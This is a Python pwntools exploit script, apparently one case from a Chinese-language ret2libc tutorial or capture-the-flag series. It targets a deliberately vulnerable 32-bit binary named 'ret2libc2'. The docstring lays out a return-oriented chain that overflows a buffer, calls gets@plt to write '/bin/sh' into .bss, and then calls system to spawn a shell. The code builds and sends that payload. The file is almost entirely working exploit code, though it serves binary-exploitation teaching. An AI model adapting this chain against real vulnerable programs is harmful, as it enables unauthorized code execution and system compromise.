#!/usr/bin/env python3
"""案例 5 ret2libc2：二进制中没有 "/bin/sh"。
先让 gets@plt 把 "/bin/sh" 写进 .bss 的 buf2；为了在 gets 返回后继续调用
system，用 pop ebx; ret 弹掉 gets 的参数，再进入 system(buf2)。
链：[填充] gets  pop_ebx  buf2  system  0xdeadbeef  buf2
      ^返回   ^gets参数 ^system返回占位 ^system参数。"""
import common
from pwn import log, p32


def run():
    elf = common.load("ret2libc2")
    g = common.gadgets(elf, ("pop_ebx", ["pop ebx", "ret"]))
    gets_plt = elf.plt["gets"]
    system_plt = elf.plt["system"]
    buf2 = elf.symbols["buf2"]
    log.info("gets@plt = %#x，system@plt = %#x，buf2 = %#x",
             gets_plt, system_plt, buf2)

    payload = b"A" * common.RET_OFFSET
    payload += p32(gets_plt) + p32(g["pop_ebx"]) + p32(buf2)
    payload += p32(system_plt) + p32(0xDEADBEEF) + p32(buf2)
    log.info("payload %d 字节，随后再送一行 \"/bin/sh\" 给 gets", len(payload))

    io = common.spawn("ret2libc2")
    io.sendlineafter(b"What do you think ?", payload)
    io.sendline(b"/bin/sh")
    common.pwned(io, "ret2libc2")


if __name__ == "__main__":
    common.run(run)
